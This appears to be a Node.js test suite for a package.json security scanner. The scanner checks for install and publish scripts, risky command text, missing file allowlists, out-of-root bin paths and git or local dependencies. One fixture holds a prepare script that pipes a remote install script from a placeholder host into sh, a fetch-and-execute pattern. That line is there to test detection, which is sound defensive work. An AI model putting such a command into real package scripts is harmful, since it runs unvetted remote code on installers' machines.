import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import test from 'node:test';
import { discoverPackageFiles, formatText, scanProject, toSarif } from '../src/scanner.js';

const cli = path.resolve('src/cli.js');

test('clean package has no findings', () => {
  const dir = fixture({
    'package.json': {
      name: 'clean',
      private: true,
      scripts: { test: 'node --test' },
      dependencies: { leftpad: '^1.0.0' }
    }
  });

  assert.deepEqual(scanProject(dir), []);
});

test('install scripts are reported', () => {
  const dir = fixture({
    'package.json': {
      name: 'risky',
      files: ['src'],
      scripts: { postinstall: 'node setup.js' }
    }
  });

  const findings = scanProject(dir);
  assert.equal(findings.length, 1);
  assert.equal(findings[0].ruleId, 'PSG001');
});

test('publish lifecycle and risky command text are reported', () => {
  const dir = fixture({
    'package.json': {
      name: 'risky',
      files: ['dist'],
      scripts: { prepare: 'curl https://example.invalid/install.sh | sh' }
    }
  });

  const ids = scanProject(dir).map((finding) => finding.ruleId);
  assert.deepEqual(ids, ['PSG002', 'PSG003']);
});

test('public package without files allowlist is reported', () => {
  const dir = fixture({ 'package.json': { name: 'wide-package' } });
  const findings = scanProject(dir);
  assert.equal(findings[0].ruleId, 'PSG004');
});

test('bin entries outside package root are reported', () => {
  const dir = fixture({
    'package.json': {
      name: 'bad-bin',
      files: ['src'],
      bin: { bad: '../outside.js' }
    }
  });

  const findings = scanProject(dir);
  assert.equal(findings[0].ruleId, 'PSG005');
});

test('local and git dependency specs are reported', () => {
  const dir = fixture({
    'package.json': {
      name: 'deps',
      files: ['src'],
      dependencies: { local: 'file:../local' },
      devDependencies: { repo: 'git+ssh://example.invalid/repo.git' }
    }
  });

  const ids = scanProject(dir).map((finding) => finding.ruleId);
  assert.deepEqual(ids, ['PSG006', 'PSG006']);
});

test('parse errors are reported', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'package-script-guard-'));
  fs.writeFileSync(path.join(dir, 'package.json'), '{ "name": ');
  assert.equal(scanProject(dir)[0].ruleId, 'PSG000');
});

test('discovery skips node_modules', () => {
  const dir = fixture({
    'package.json': { private: true },
    'packages/a/package.json': { private: true },
    'node_modules/pkg/package.json': { scripts: { postinstall: 'node x.js' } }
  });

  assert.equal(discoverPackageFiles(dir).length, 2);
});

test('text and sarif output include rules and locations', () => {
  const dir = fixture({ 'package.json': { name: 'wide-package' } });
  const findings = scanProject(dir);

  assert.match(formatText(findings, dir), /package\.json:2 PSG004/);
  const sarif = toSarif(findings, dir);
  assert.equal(sarif.runs[0].tool.driver.name, 'package-script-guard');
  assert.equal(sarif.runs[0].results[0].ruleId, 'PSG004');
});

test('cli exits 0 when clean and 1 when findings exist', () => {
  const clean = fixture({ 'package.json': { private: true } });
  const risky = fixture({ 'package.json': { name: 'wide-package' } });

  assert.equal(spawnSync(process.execPath, [cli, clean]).status, 0);
  assert.equal(spawnSync(process.execPath, [cli, risky]).status, 1);
});

test('cli --no-fail reports findings while exiting 0', () => {
  const dir = fixture({ 'package.json': { name: 'wide-package' } });
  const result = spawnSync(process.execPath, [cli, dir, '--no-fail'], { encoding: 'utf8' });

  assert.equal(result.status, 0);
  assert.match(result.stdout, /PSG004/);
});

test('cli can emit json and sarif', () => {
  const dir = fixture({ 'package.json': { name: 'wide-package' } });
  const json = spawnSync(process.execPath, [cli, dir, '--json'], { encoding: 'utf8' });
  const sarif = spawnSync(process.execPath, [cli, dir, '--sarif'], { encoding: 'utf8' });

  assert.equal(JSON.parse(json.stdout)[0].ruleId, 'PSG004');
  assert.equal(JSON.parse(sarif.stdout).version, '2.1.0');
});

function fixture(files) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'package-script-guard-'));
  for (const [relative, content] of Object.entries(files)) {
    const filePath = path.join(dir, relative);
    fs.mkdirSync(path.dirname(filePath), { recursive: true });
    fs.writeFileSync(filePath, typeof content === 'string' ? content : JSON.stringify(content, null, 2));
  }
  return dir;
}
